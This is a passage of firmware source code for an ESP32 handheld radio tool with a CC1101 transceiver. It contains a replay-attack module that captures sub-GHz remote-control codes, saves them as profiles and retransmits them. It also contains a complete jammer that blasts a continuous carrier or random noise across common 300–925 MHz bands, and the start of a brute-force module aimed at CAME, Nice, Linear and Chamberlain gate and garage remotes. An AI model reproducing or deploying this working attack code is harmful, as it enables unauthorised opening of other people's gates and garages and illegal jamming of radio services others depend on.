    tft.setCursor(10, 170);
    tft.printf("RSSI: %d dBm", ELECHOUSE_cc1101.getRssi());

    tft.setCursor(10, 185);
    tft.setTextColor(TFT_CYAN);
    tft.println("Touch to continue...");

    unsigned long diagStart = millis();
    while (millis() - diagStart < 3000) {
        if (ts.touched()) {
            delay(100);
            break;
        }
        delay(50);
        yield();
    }

    updateDisplay();
    uiDrawn = false;
}

void ReplayAttackLoop() {
    runUI();

    static unsigned long lastDebounceTime = 0;
    const unsigned long debounceDelay = 200;

    int btnLeftState = pcf.digitalRead(SUB_BTN_LEFT);
    int btnRightState = pcf.digitalRead(SUB_BTN_RIGHT);
    int btnSelectState = pcf.digitalRead(SUB_BTN_UP);
    int btnDownState = pcf.digitalRead(SUB_BTN_DOWN);

    do_sampling();
    delay(10);
    epochSUB++;

    static unsigned long lastRssiUpdate = 0;
    static unsigned long gdo2TransitionCount = 0;
    static int lastGdo2State = -1;

    int currentPin = digitalRead(CC1101_GDO2_PIN);
    if (lastGdo2State != -1 && currentPin != lastGdo2State) {
        gdo2TransitionCount++;
    }
    lastGdo2State = currentPin;

    if (millis() - lastRssiUpdate > 500) {
        int liveRssi = ELECHOUSE_cc1101.getRssi();
        byte mode = ELECHOUSE_cc1101.getMode();

        tft.fillRect(170, 55, 50, 10, TFT_BLACK);
        tft.setCursor(170, 55);
        tft.setTextSize(1);
        tft.setTextColor(liveRssi > -70 ? TFT_YELLOW : TFT_WHITE);
        tft.printf("%d", liveRssi);

        tft.fillRect(0, 305, 240, 15, TFT_BLACK);
        tft.setCursor(5, 305);
        tft.setTextSize(1);

        tft.setTextColor(mode == 2 ? TFT_YELLOW : ORANGE);
        tft.printf("M:%d ", mode);

        tft.setTextColor(liveRssi > -70 ? TFT_YELLOW : TFT_WHITE);
        tft.printf("R:%d ", liveRssi);

        tft.setTextColor(gdo2TransitionCount > 0 ? TFT_YELLOW : ORANGE);
        tft.printf("G%d:%d T:%lu", CC1101_GDO2_PIN, currentPin, gdo2TransitionCount);

        Serial.printf("[DEBUG] RSSI=%d GDO2(GPIO%d)=%d T=%lu avail=%d val=%lu bits=%u\n",
                      liveRssi, CC1101_GDO2_PIN, currentPin, gdo2TransitionCount,
                      mySwitch.available(), mySwitch.getReceivedValue(), mySwitch.getReceivedBitlength());

        lastRssiUpdate = millis();
    }

    if (epochSUB >= (unsigned int)tft.width()) {
        epochSUB = 0;
    }

    // Auto-scan frequency sweep
    if (autoScanMode) {
        unsigned long now = millis();

        if (autoScanPaused) {
            if (now - autoScanPauseTime >= AUTO_SCAN_PAUSE_MS) {
                autoScanPaused = false;
                autoScanIndex = (autoScanIndex + 1) % numFrequenciesReplay;
                autoScanLastChange = now;
                ELECHOUSE_cc1101.setSidle();
                ELECHOUSE_cc1101.setMHZ(subghz_frequency_list[autoScanIndex] / 1000000.0);
                ELECHOUSE_cc1101.SetRx();
                updateDisplay();
            }
        } else {
            if (now - autoScanLastChange >= AUTO_SCAN_DWELL_MS) {
                int scanRssi = ELECHOUSE_cc1101.getRssi();
                if (scanRssi > AUTO_SCAN_RSSI_THRESHOLD) {
                    autoScanPaused = true;
                    autoScanPauseTime = now;
                    updateDisplay();
                } else {
                    autoScanIndex = (autoScanIndex + 1) % numFrequenciesReplay;
                    autoScanLastChange = now;
                    ELECHOUSE_cc1101.setSidle();
                    ELECHOUSE_cc1101.setMHZ(subghz_frequency_list[autoScanIndex] / 1000000.0);
                    ELECHOUSE_cc1101.SetRx();
                    updateDisplay();
                }
            }
        }
    }

    if (btnRightState == LOW && millis() - lastDebounceTime > debounceDelay) {
        if (autoScanMode) {
            autoScanMode = false;
            autoScanPaused = false;
            currentFrequencyIndex = 0;
        } else if (currentFrequencyIndex >= numFrequenciesReplay - 1) {
            autoScanMode = true;
            autoScanIndex = 0;
            autoScanLastChange = millis();
            autoScanPaused = false;
        } else {
            currentFrequencyIndex++;
        }
        ELECHOUSE_cc1101.setSidle();
        ELECHOUSE_cc1101.setMHZ(subghz_frequency_list[autoScanMode ? autoScanIndex : currentFrequencyIndex] / 1000000.0);
        ELECHOUSE_cc1101.SetRx();
        EEPROM.put(ADDR_FREQ, currentFrequencyIndex);
        EEPROM.commit();
        updateDisplay();
        lastDebounceTime = millis();
    }

    if (btnLeftState == LOW && millis() - lastDebounceTime > debounceDelay) {
        if (autoScanMode) {
            autoScanMode = false;
            autoScanPaused = false;
            currentFrequencyIndex = numFrequenciesReplay - 1;
        } else if (currentFrequencyIndex <= 0) {
            autoScanMode = true;
            autoScanIndex = 0;
            autoScanLastChange = millis();
            autoScanPaused = false;
        } else {
            currentFrequencyIndex--;
        }
        ELECHOUSE_cc1101.setSidle();
        ELECHOUSE_cc1101.setMHZ(subghz_frequency_list[autoScanMode ? autoScanIndex : currentFrequencyIndex] / 1000000.0);
        ELECHOUSE_cc1101.SetRx();
        EEPROM.put(ADDR_FREQ, currentFrequencyIndex);
        EEPROM.commit();
        updateDisplay();
        lastDebounceTime = millis();
    }

    if (mySwitch.available()) {
        receivedValue = mySwitch.getReceivedValue();
        receivedBitLength = mySwitch.getReceivedBitlength();
        receivedProtocol = mySwitch.getReceivedProtocol();

        EEPROM.put(ADDR_VALUE, receivedValue);
        EEPROM.put(ADDR_BITLEN, receivedBitLength);
        EEPROM.put(ADDR_PROTO, receivedProtocol);
        EEPROM.commit();

        updateDisplay();
        mySwitch.resetAvailable();
    }

    if (btnSelectState == LOW && receivedValue != 0 && millis() - lastDebounceTime > debounceDelay) {
        sendSignal();
        lastDebounceTime = millis();
    }

    if (btnDownState == LOW && millis() - lastDebounceTime > debounceDelay) {
        saveProfile();
        lastDebounceTime = millis();
    }
}

}  // namespace replayat


/*
 * Saved Profile
 */

namespace SavedProfile {

static bool uiDrawn = false;

static constexpr int EEPROM_SIZE = 1440;
static constexpr int ADDR_PROFILE_START = 1300;
static constexpr int MAX_NAME_LENGTH = 16;
static constexpr int MAX_PROFILES = 4;

static constexpr int SUB_SCREEN_WIDTH = 240;
static constexpr int SUB_SCREEN_HEIGHT = 320;

RCSwitch mySwitch = RCSwitch();

struct Profile {
    uint32_t frequency;
    unsigned long value;
    int bitLength;
    int protocol;
    char name[MAX_NAME_LENGTH];
};

static constexpr int PROFILE_SIZE = sizeof(Profile);

int profileCount = 0;
int currentProfileIndex = 0;
int yshift = 40;

void updateDisplay() {
    tft.fillRect(0, 40, 240, 280, TFT_BLACK);
    tft.setCursor(5, 5 + yshift);
    tft.setTextColor(TFT_YELLOW);
    tft.print("Saved Profiles");

    if (profileCount == 0) {
        tft.setCursor(10, 35 + yshift);
        tft.setTextColor(TFT_WHITE);
        tft.print("No profiles saved.");
        return;
    }

    Profile selectedProfile;
    int addr = ADDR_PROFILE_START + (currentProfileIndex * PROFILE_SIZE);
    EEPROM.get(addr, selectedProfile);

    if (selectedProfile.value == 0) {
        tft.setCursor(10, 50 + yshift);
        tft.setTextColor(TFT_WHITE);
        tft.print("No valid profile.");
        return;
    }

    tft.setCursor(10, 30 + yshift);
    tft.setTextColor(TFT_CYAN);
    tft.printf("Profile %d/%d", currentProfileIndex + 1, profileCount);

    tft.setCursor(10, 50 + yshift);
    tft.setTextColor(TFT_WHITE);
    tft.print("Name: ");
    tft.print(selectedProfile.name);

    tft.setCursor(10, 70 + yshift);
    tft.printf("Freq: %.2f MHz", selectedProfile.frequency / 1000000.0);

    tft.setCursor(10, 90 + yshift);
    tft.printf("Val: %lu", selectedProfile.value);

    tft.setCursor(10, 110 + yshift);
    tft.printf("BitLen: %d", selectedProfile.bitLength);

    tft.setCursor(10, 130 + yshift);
    tft.printf("Protocol: %d", selectedProfile.protocol);
}

void transmitProfile(int index) {
    Profile profileToSend;
    int addr = ADDR_PROFILE_START + (index * PROFILE_SIZE);
    EEPROM.get(addr, profileToSend);

    ELECHOUSE_cc1101.setSidle();
    ELECHOUSE_cc1101.setMHZ(profileToSend.frequency / 1000000.0);

    mySwitch.disableReceive();
    replayat::subghz_receive_active = false;
    delay(100);
    ELECHOUSE_cc1101.SetTx();

    tft.fillRect(0, 40, 240, 280, TFT_BLACK);
    tft.setCursor(10, 30 + yshift);
    tft.setTextColor(TFT_WHITE);
    tft.print("Sending ");
    tft.print(profileToSend.name);
    tft.print(" (RMT)...");
    tft.setCursor(10, 50 + yshift);
    tft.print("Value: ");
    tft.print(profileToSend.value);

    bool success = false;
    if (profileToSend.protocol >= 1 && profileToSend.protocol < replayat::NUM_RC_PROTOCOLS) {
        success = replayat::rmtReplaySend(profileToSend.protocol, profileToSend.value,
                                          profileToSend.bitLength, 10);
    }

    if (!success) {
        Serial.println("[PROFILE-TX] Falling back to RCSwitch");
        ::subbrute::deinitRMT();
        mySwitch.enableTransmit(CC1101_GDO0_PIN);
        mySwitch.setProtocol(profileToSend.protocol);
        mySwitch.send(profileToSend.value, profileToSend.bitLength);
        mySwitch.disableTransmit();
    }

    delay(500);
    tft.fillRect(0, 40, 240, 280, TFT_BLACK);
    tft.setCursor(10, 30 + yshift);
    tft.print("Done!");

    ELECHOUSE_cc1101.SetRx();
    delay(100);
    mySwitch.enableReceive(CC1101_GDO2_PIN);
    replayat::subghz_receive_active = true;

    delay(500);
    updateDisplay();
}

void loadProfileCount() {
    EEPROM.get(ADDR_PROFILE_START - 4, profileCount);

    if (profileCount < 0 || profileCount > MAX_PROFILES) {
        profileCount = 0;
        EEPROM.put(ADDR_PROFILE_START - 4, profileCount);
        EEPROM.commit();
    }
}

void printProfiles() {
    Serial.println("Saved Profiles:");
    for (int i = 0; i < profileCount; i++) {
        Profile savedProfile;
        int addr = ADDR_PROFILE_START + (i * PROFILE_SIZE);
        EEPROM.get(addr, savedProfile);

        if (savedProfile.value != 0) {
            Serial.printf("Profile %d:\n", i + 1);
            Serial.printf("  Name: %s\n", savedProfile.name);
            Serial.printf("  Frequency: %.2f MHz\n", savedProfile.frequency / 1000000.0);
            Serial.printf("  Value: %lu\n", savedProfile.value);
            Serial.printf("  Bit Length: %d\n", savedProfile.bitLength);
            Serial.printf("  Protocol: %d\n", savedProfile.protocol);
            Serial.println("-------------------------");
        }
    }
}

void deleteProfile(int index) {
    if (index >= profileCount || index < 0) return;

    Profile deletedProfile;
    int addr = ADDR_PROFILE_START + (index * PROFILE_SIZE);
    EEPROM.get(addr, deletedProfile);

    for (int i = index; i < profileCount - 1; i++) {
        Profile nextProfile;
        int nextAddr = ADDR_PROFILE_START + ((i + 1) * PROFILE_SIZE);
        EEPROM.get(nextAddr, nextProfile);

        int curAddr = ADDR_PROFILE_START + (i * PROFILE_SIZE);
        EEPROM.put(curAddr, nextProfile);
    }

    Profile emptyProfile = {0, 0, 0, 0, ""};
    EEPROM.put(ADDR_PROFILE_START + ((profileCount - 1) * PROFILE_SIZE), emptyProfile);

    profileCount--;
    EEPROM.put(ADDR_PROFILE_START - 4, profileCount);
    EEPROM.commit();

    if (profileCount == 0) {
        currentProfileIndex = 0;
    } else if (currentProfileIndex >= profileCount) {
        currentProfileIndex = profileCount - 1;
    }

    tft.fillRect(0, 40, 240, 280, TFT_BLACK);
    tft.setCursor(10, 30 + yshift);
    tft.setTextColor(TFT_WHITE);
    tft.print("Removed: ");
    tft.print(deletedProfile.name);

    delay(1000);
    updateDisplay();
}

void runUI() {
    static constexpr int STATUS_BAR_Y_OFFSET = 20;
    static constexpr int STATUS_BAR_HEIGHT = 16;
    static constexpr int ICON_SIZE = 16;
    static constexpr int ICON_NUM = 5;

    static int iconX[ICON_NUM] = {90, 130, 170, 210, 10};
    static int iconY = STATUS_BAR_Y_OFFSET;

    static const unsigned char* icons[ICON_NUM] = {
        bitmap_icon_sort_down_minus,
        bitmap_icon_sort_up_plus,
        bitmap_icon_antenna,
        bitmap_icon_recycle,
        bitmap_icon_go_back
    };

    if (!uiDrawn) {
        tft.drawLine(0, 19, 240, 19, TFT_WHITE);
        tft.fillRect(0, STATUS_BAR_Y_OFFSET, SUB_SCREEN_WIDTH, STATUS_BAR_HEIGHT, DARK_GRAY);

        for (int i = 0; i < ICON_NUM; i++) {
            if (icons[i] != NULL) {
                tft.drawBitmap(iconX[i], iconY, icons[i], ICON_SIZE, ICON_SIZE, TFT_WHITE);
            }
        }
        tft.drawLine(0, STATUS_BAR_Y_OFFSET + STATUS_BAR_HEIGHT, SUB_SCREEN_WIDTH, STATUS_BAR_Y_OFFSET + STATUS_BAR_HEIGHT, ORANGE);
        uiDrawn = true;
    }

    static unsigned long lastAnimationTime = 0;
    static int animationState = 0;
    static int activeIcon = -1;

    if (animationState > 0 && millis() - lastAnimationTime >= 150) {
        if (animationState == 1) {
            tft.drawBitmap(iconX[activeIcon], iconY, icons[activeIcon], ICON_SIZE, ICON_SIZE, TFT_WHITE);
            animationState = 2;

            switch (activeIcon) {
                case 0:
                    if (profileCount > 0) {
                        currentProfileIndex = (currentProfileIndex + 1) % profileCount;
                        updateDisplay();
                    }
                    break;
                case 1:
                    if (profileCount > 0) {
                        currentProfileIndex = (currentProfileIndex - 1 + profileCount) % profileCount;
                        updateDisplay();
                    }
                    break;
                case 2:
                    if (profileCount > 0) {
                        transmitProfile(currentProfileIndex);
                    }
                    break;
                case 3:
                    if (profileCount > 0) {
                        deleteProfile(currentProfileIndex);
                    }
                    break;
                case 4:
                    feature_exit_requested = true;
                    cleanupSubGHz();
                    setupTouchscreen();
                    break;
            }
        } else if (animationState == 2) {
            animationState = 0;
            activeIcon = -1;
        }
        lastAnimationTime = millis();
    }

    static unsigned long lastTouchCheck = 0;
    const unsigned long touchCheckInterval = 50;

    if (millis() - lastTouchCheck >= touchCheckInterval) {
        if (ts.touched() && feature_active) {
            TS_Point p = ts.getPoint();
            int x = ::map(p.x, TS_MINX, TS_MAXX, 0, SUB_SCREEN_WIDTH - 1);
            int y = ::map(p.y, TS_MAXY, TS_MINY, 0, SUB_SCREEN_HEIGHT - 1);

            if (y > STATUS_BAR_Y_OFFSET && y < STATUS_BAR_Y_OFFSET + STATUS_BAR_HEIGHT) {
                for (int i = 0; i < ICON_NUM; i++) {
                    if (x > iconX[i] && x < iconX[i] + ICON_SIZE) {
                        if (icons[i] != NULL && animationState == 0) {
                            tft.drawBitmap(iconX[i], iconY, icons[i], ICON_SIZE, ICON_SIZE, TFT_BLACK);
                            animationState = 1;
                            activeIcon = i;
                            lastAnimationTime = millis();
                        }
                        break;
                    }
                }
            }
        }
        lastTouchCheck = millis();
    }
}

void saveSetup() {
    prepareRadioBusForCC1101();

    EEPROM.begin(EEPROM_SIZE);
    loadProfileCount();
    printProfiles();

    pcf.pinMode(SUB_BTN_LEFT, INPUT_PULLUP);
    pcf.pinMode(SUB_BTN_RIGHT, INPUT_PULLUP);
    pcf.pinMode(SUB_BTN_DOWN, INPUT_PULLUP);
    pcf.pinMode(SUB_BTN_UP, INPUT_PULLUP);

    tft.setRotation(2);
    tft.fillScreen(TFT_BLACK);
    tft.setTextColor(TFT_WHITE);

    setupTouchscreen();

    float currentBatteryVoltage = readBatteryVoltage();
    drawStatusBar(currentBatteryVoltage, false);
    uiDrawn = false;

    ELECHOUSE_cc1101.setGDO(CC1101_GDO0_PIN, CC1101_GDO2_PIN);
    ELECHOUSE_cc1101.Init();
    ELECHOUSE_cc1101.setCCMode(0);
    ELECHOUSE_cc1101.setModulation(2);
    ELECHOUSE_cc1101.SetRx();

    mySwitch.enableReceive(CC1101_GDO2_PIN);
    replayat::subghz_receive_active = true;
    mySwitch.enableTransmit(CC1101_GDO0_PIN);

    updateDisplay();
}

void saveLoop() {
    runUI();

    static unsigned long lastDebounceTime = 0;
    const unsigned long debounceDelay = 200;

    int btnLeftState = pcf.digitalRead(SUB_BTN_LEFT);
    int btnRightState = pcf.digitalRead(SUB_BTN_RIGHT);
    int btnSelectState = pcf.digitalRead(SUB_BTN_DOWN);
    int btnUpState = pcf.digitalRead(SUB_BTN_UP);

    if (profileCount > 0) {
        if (btnRightState == LOW && millis() - lastDebounceTime > debounceDelay) {
            currentProfileIndex = (currentProfileIndex + 1) % profileCount;
            updateDisplay();
            lastDebounceTime = millis();
        }

        if (btnLeftState == LOW && millis() - lastDebounceTime > debounceDelay) {
            currentProfileIndex = (currentProfileIndex - 1 + profileCount) % profileCount;
            updateDisplay();
            lastDebounceTime = millis();
        }

        if (btnSelectState == LOW && millis() - lastDebounceTime > debounceDelay) {
            transmitProfile(currentProfileIndex);
            lastDebounceTime = millis();
        }

        if (btnUpState == LOW && millis() - lastDebounceTime > debounceDelay) {
            deleteProfile(currentProfileIndex);
            lastDebounceTime = millis();
        }
    } else {
        tft.setCursor(10, 50 + yshift);
        tft.setTextColor(TFT_WHITE);
        tft.print("No profiles to select.");
    }
}

}  // namespace SavedProfile


/*
 * SubGHz Jammer
 */

namespace subjammer {

static bool uiDrawn = false;
static unsigned long lastDebounceTime = 0;
const unsigned long debounceDelay = 200;

static constexpr int SUB_SCREEN_WIDTH = 240;
static constexpr int SUB_SCREEN_HEIGHT = 320;

static constexpr int RMT_NOISE_BATCH = 64;
static constexpr int NOISE_MIN_PULSE = 10;
static constexpr int NOISE_MAX_PULSE = 200;

bool jammingRunning = false;
bool continuousMode = true;
bool autoMode = false;
unsigned long lastSweepTime = 0;
const unsigned long sweepInterval = 1000;

static const uint32_t subghz_frequency_list[] = {
    300000000, 303875000, 304250000, 310000000, 315000000, 318000000,
    390000000, 418000000, 433075000, 433420000, 433920000, 434420000,
    434775000, 438900000, 868350000, 915000000, 925000000
};
const int numFrequencies = sizeof(subghz_frequency_list) / sizeof(subghz_frequency_list[0]);
int currentFrequencyIndex = 4;
float targetFrequency = subghz_frequency_list[currentFrequencyIndex] / 1000000.0;

static rmt_item32_t noiseSymbols[RMT_NOISE_BATCH];

void updateDisplay() {
    int yshift = 20;

    tft.fillRect(0, 40, 240, 80, TFT_BLACK);
    tft.drawLine(0, 79, 235, 79, TFT_WHITE);

    tft.setTextSize(1);
    tft.setCursor(5, 22 + yshift);
    tft.setTextColor(TFT_CYAN);
    tft.print("Freq:");
    tft.setCursor(40, 22 + yshift);
    if (autoMode) {
        tft.setTextColor(ORANGE);
        tft.print("Auto: ");
        tft.setTextColor(TFT_WHITE);
        tft.print(targetFrequency, 1);
        int progress = map(currentFrequencyIndex, 0, numFrequencies - 1, 0, 240);
        tft.fillRect(0, 60 + yshift, 240, 4, TFT_BLACK);
        tft.fillRect(0, 60 + yshift, progress, 4, ORANGE);
        if (jammingRunning && millis() % 1000 < 500) {
            tft.fillCircle(220, 22 + yshift, 2, TFT_YELLOW);
        } else {
            tft.fillCircle(220, 22 + yshift, 2, TFT_BLACK);
        }
    } else {
        tft.setTextColor(TFT_WHITE);
        tft.print(targetFrequency, 2);
        tft.print(" MHz");
    }

    tft.setCursor(130, 22 + yshift);
    tft.setTextColor(TFT_CYAN);
    tft.print("Mode:");
    tft.setCursor(165, 22 + yshift);
    tft.setTextColor(TFT_YELLOW);
    tft.print(continuousMode ? "Cont" : "Noise");

    tft.setCursor(5, 42 + yshift);
    tft.setTextColor(TFT_CYAN);
    tft.print("Status:");
    tft.setCursor(50, 42 + yshift);
    if (jammingRunning) {
        tft.setTextColor(ORANGE);
        tft.print("Jamming");
    } else {
        tft.setTextColor(TFT_YELLOW);
        tft.print("Idle   ");
    }
}

bool rmtNoiseBurst() {
    if (!::subbrute::rmtInitialized) {
        if (!::subbrute::initRMT()) {
            return false;
        }
    }

    for (int i = 0; i < RMT_NOISE_BATCH; i++) {
        uint16_t highTime = random(NOISE_MIN_PULSE, NOISE_MAX_PULSE);
        uint16_t lowTime = random(NOISE_MIN_PULSE, NOISE_MAX_PULSE);

        noiseSymbols[i].level0 = 1;
        noiseSymbols[i].duration0 = highTime;
        noiseSymbols[i].level1 = 0;
        noiseSymbols[i].duration1 = lowTime;
    }

    ::subbrute::rmtTransmit(noiseSymbols, RMT_NOISE_BATCH);
    yield();

    return jammingRunning;
}

void runUI() {
    static constexpr int STATUS_BAR_Y_OFFSET = 20;
    static constexpr int STATUS_BAR_HEIGHT = 16;
    static constexpr int ICON_SIZE = 16;
    static constexpr int ICON_NUM = 6;

    static int iconX[ICON_NUM] = {50, 90, 130, 170, 210, 10};
    static int iconY = STATUS_BAR_Y_OFFSET;

    static const unsigned char* icons[ICON_NUM] = {
        bitmap_icon_power,
        bitmap_icon_antenna,
        bitmap_icon_random,
        bitmap_icon_sort_down_minus,
        bitmap_icon_sort_up_plus,
        bitmap_icon_go_back
    };

    if (!uiDrawn) {
        tft.drawLine(0, 19, 240, 19, TFT_WHITE);
        tft.fillRect(0, STATUS_BAR_Y_OFFSET, SUB_SCREEN_WIDTH, STATUS_BAR_HEIGHT, DARK_GRAY);

        for (int i = 0; i < ICON_NUM; i++) {
            if (icons[i] != NULL) {
                tft.drawBitmap(iconX[i], iconY, icons[i], ICON_SIZE, ICON_SIZE, TFT_WHITE);
            }
        }
        tft.drawLine(0, STATUS_BAR_Y_OFFSET + STATUS_BAR_HEIGHT, SUB_SCREEN_WIDTH, STATUS_BAR_Y_OFFSET + STATUS_BAR_HEIGHT, ORANGE);
        uiDrawn = true;
    }

    static unsigned long lastAnimationTime = 0;
    static int animationState = 0;
    static int activeIcon = -1;

    if (animationState > 0 && millis() - lastAnimationTime >= 150) {
        if (animationState == 1) {
            tft.drawBitmap(iconX[activeIcon], iconY, icons[activeIcon], ICON_SIZE, ICON_SIZE, TFT_WHITE);
            animationState = 2;

            switch (activeIcon) {
                case 0:
                    jammingRunning = !jammingRunning;
                    if (jammingRunning) {
                        Serial.println("Jamming started");
                        ELECHOUSE_cc1101.setMHZ(targetFrequency);
                        ELECHOUSE_cc1101.SetTx();
                    } else {
                        Serial.println("Jamming stopped");
                        ELECHOUSE_cc1101.setSidle();
                        ::subbrute::deinitRMT();
                        pinMode(CC1101_GDO0_PIN, OUTPUT);
                        digitalWrite(CC1101_GDO0_PIN, LOW);
                    }
                    updateDisplay();
                    lastDebounceTime = millis();
                    break;
                case 1:
                    continuousMode = !continuousMode;
                    Serial.print("Jamming mode: ");
                    Serial.println(continuousMode ? "Continuous Carrier" : "Noise");
                    updateDisplay();
                    lastDebounceTime = millis();
                    break;
                case 2:
                    autoMode = !autoMode;
                    Serial.print("Frequency mode: ");
                    Serial.println(autoMode ? "Automatic" : "Manual");
                    if (autoMode) {
                        currentFrequencyIndex = 0;
                        targetFrequency = subghz_frequency_list[currentFrequencyIndex] / 1000000.0;
                        ELECHOUSE_cc1101.setMHZ(targetFrequency);
                    }
                    updateDisplay();
                    lastDebounceTime = millis();
                    break;
                case 3:
                    currentFrequencyIndex = (currentFrequencyIndex - 1 + numFrequencies) % numFrequencies;
                    targetFrequency = subghz_frequency_list[currentFrequencyIndex] / 1000000.0;
                    ELECHOUSE_cc1101.setMHZ(targetFrequency);
                    Serial.printf("Switched to: %.2f MHz\n", targetFrequency);
                    updateDisplay();
                    lastDebounceTime = millis();
                    break;
                case 4:
                    currentFrequencyIndex = (currentFrequencyIndex + 1) % numFrequencies;
                    targetFrequency = subghz_frequency_list[currentFrequencyIndex] / 1000000.0;
                    ELECHOUSE_cc1101.setMHZ(targetFrequency);
                    Serial.printf("Switched to: %.2f MHz\n", targetFrequency);
                    updateDisplay();
                    lastDebounceTime = millis();
                    break;
                case 5:
                    jammingRunning = false;
                    feature_exit_requested = true;
                    cleanupSubGHz();
                    setupTouchscreen();
                    break;
            }
        } else if (animationState == 2) {
            animationState = 0;
            activeIcon = -1;
        }
        lastAnimationTime = millis();
    }

    static unsigned long lastTouchCheck = 0;
    const unsigned long touchCheckInterval = 50;

    if (millis() - lastTouchCheck >= touchCheckInterval) {
        if (ts.touched() && feature_active) {
            TS_Point p = ts.getPoint();
            int x = ::map(p.x, TS_MINX, TS_MAXX, 0, SUB_SCREEN_WIDTH - 1);
            int y = ::map(p.y, TS_MAXY, TS_MINY, 0, SUB_SCREEN_HEIGHT - 1);

            if (y > STATUS_BAR_Y_OFFSET && y < STATUS_BAR_Y_OFFSET + STATUS_BAR_HEIGHT) {
                for (int i = 0; i < ICON_NUM; i++) {
                    if (x > iconX[i] && x < iconX[i] + ICON_SIZE) {
                        if (icons[i] != NULL && animationState == 0) {
                            tft.drawBitmap(iconX[i], iconY, icons[i], ICON_SIZE, ICON_SIZE, TFT_BLACK);
                            animationState = 1;
                            activeIcon = i;
                            lastAnimationTime = millis();
                        }
                        break;
                    }
                }
            }
        }
        lastTouchCheck = millis();
    }
}

void subjammerSetup() {
    Serial.println("[JAMMER-SETUP] Initializing Sub-GHz Jammer...");
    Serial.flush();

    prepareRadioBusForCC1101();

    ELECHOUSE_cc1101.setGDO0(CC1101_GDO0_PIN);
    ELECHOUSE_cc1101.Init();
    ELECHOUSE_cc1101.setModulation(2);  // ASK/OOK
    ELECHOUSE_cc1101.setRxBW(500.0);
    ELECHOUSE_cc1101.setPA(12);         // +12 dBm
    ELECHOUSE_cc1101.setMHZ(targetFrequency);

    // Hardware RNG seed (safe on ESP32-S3; GPIO 0 is not an ADC pin on S3)
    randomSeed(esp_random());

    pcf.pinMode(SUB_BTN_LEFT, INPUT_PULLUP);
    pcf.pinMode(SUB_BTN_RIGHT, INPUT_PULLUP);
    pcf.pinMode(SUB_BTN_DOWN, INPUT_PULLUP);
    pcf.pinMode(SUB_BTN_UP, INPUT_PULLUP);
    delay(100);

    tft.setRotation(2);
    tft.fillScreen(TFT_BLACK);

    setupTouchscreen();

    float currentBatteryVoltage = readBatteryVoltage();
    drawStatusBar(currentBatteryVoltage, false);
    jammingRunning = false;
    updateDisplay();
    uiDrawn = false;
}

void subjammerLoop() {
    runUI();

    int btnLeftState = pcf.digitalRead(SUB_BTN_LEFT);
    int btnRightState = pcf.digitalRead(SUB_BTN_RIGHT);
    int btnUpState = pcf.digitalRead(SUB_BTN_UP);
    int btnDownState = pcf.digitalRead(SUB_BTN_DOWN);

    if (btnUpState == LOW && millis() - lastDebounceTime > debounceDelay) {
        jammingRunning = !jammingRunning;
        if (jammingRunning) {
            Serial.println("Jamming started");
            ELECHOUSE_cc1101.setMHZ(targetFrequency);
            ELECHOUSE_cc1101.SetTx();
        } else {
            Serial.println("Jamming stopped");
            ELECHOUSE_cc1101.setSidle();
            ::subbrute::deinitRMT();
            pinMode(CC1101_GDO0_PIN, OUTPUT);
            digitalWrite(CC1101_GDO0_PIN, LOW);
        }
        updateDisplay();
        lastDebounceTime = millis();
    }

    if (btnRightState == LOW && !autoMode && millis() - lastDebounceTime > debounceDelay) {
        currentFrequencyIndex = (currentFrequencyIndex + 1) % numFrequencies;
        targetFrequency = subghz_frequency_list[currentFrequencyIndex] / 1000000.0;
        ELECHOUSE_cc1101.setMHZ(targetFrequency);
        Serial.printf("Switched to: %.2f MHz\n", targetFrequency);
        updateDisplay();
        lastDebounceTime = millis();
    }

    if (btnLeftState == LOW && !autoMode && millis() - lastDebounceTime > debounceDelay) {
        continuousMode = !continuousMode;
        Serial.print("Jamming mode: ");
        Serial.println(continuousMode ? "Continuous Carrier" : "Noise");
        updateDisplay();
        lastDebounceTime = millis();
    }

    if (btnDownState == LOW && millis() - lastDebounceTime > debounceDelay) {
        autoMode = !autoMode;
        Serial.print("Frequency mode: ");
        Serial.println(autoMode ? "Automatic" : "Manual");
        if (autoMode) {
            currentFrequencyIndex = 0;
            targetFrequency = subghz_frequency_list[currentFrequencyIndex] / 1000000.0;
            ELECHOUSE_cc1101.setMHZ(targetFrequency);
        }
        updateDisplay();
        lastDebounceTime = millis();
    }

    if (jammingRunning) {
        if (autoMode) {
            if (millis() - lastSweepTime >= sweepInterval) {
                currentFrequencyIndex = (currentFrequencyIndex + 1) % numFrequencies;
                targetFrequency = subghz_frequency_list[currentFrequencyIndex] / 1000000.0;
                ELECHOUSE_cc1101.setMHZ(targetFrequency);
                ELECHOUSE_cc1101.SetTx();
                Serial.printf("Sweeping: %.2f MHz\n", targetFrequency);
                updateDisplay();
                lastSweepTime = millis();
            }
        }

        if (continuousMode) {
            // Ensure GPIO control is released from RMT before driving GDO0 HIGH
            if (::subbrute::rmtInitialized) {
                ::subbrute::deinitRMT();
                pinMode(CC1101_GDO0_PIN, OUTPUT);
            }
            ELECHOUSE_cc1101.SpiWriteReg(CC1101_TXFIFO, 0xFF);
            ELECHOUSE_cc1101.SpiStrobe(CC1101_STX);
            digitalWrite(CC1101_GDO0_PIN, HIGH);
        } else {
            if (!rmtNoiseBurst()) {
                for (int i = 0; i < 10; i++) {
                    uint32_t noise = random(16777216);
                    ELECHOUSE_cc1101.SpiWriteReg(CC1101_TXFIFO, noise >> 16);
                    ELECHOUSE_cc1101.SpiWriteReg(CC1101_TXFIFO, (noise >> 8) & 0xFF);
                    ELECHOUSE_cc1101.SpiWriteReg(CC1101_TXFIFO, noise & 0xFF);
                    ELECHOUSE_cc1101.SpiStrobe(CC1101_STX);
                    delayMicroseconds(50);
                }
            }
        }
    }
}

}  // namespace subjammer


/*
 * Sub-GHz Brute Force Attack
 * Supports: CAME 12-bit, Nice 12-bit, Linear 10-bit, Chamberlain 9-bit
 * Uses De Bruijn sequence optimization for binary protocols
 */

namespace subbrute {

static bool uiDrawn = false;

static constexpr int SUB_SCREEN_WIDTH = 240;
static constexpr int SUB_SCREEN_HEIGHT = 320;

void updateBruteDisplay();
void drawHeader();

enum Protocol {
    PROTO_CAME_12 = 0,
    PROTO_NICE_12 = 1,
    PROTO_LINEAR_10 = 2,
    PROTO_CHAMBERLAIN_9 = 3,
    PROTO_COUNT = 4
};

struct ProtocolDef {
    const char* name;
    uint32_t frequency;
    uint8_t bitLength;
    uint16_t shortPulse;
    uint16_t longPulse;
    uint16_t pilotHigh;
    uint16_t pilotLow;
    uint16_t interCodeDelay;
    uint8_t repetitions;
};

const ProtocolDef protocols[PROTO_COUNT] = {
    {"CAME 12-bit",   433920000, 12, 250, 500,  250,  9000, 100, 3},
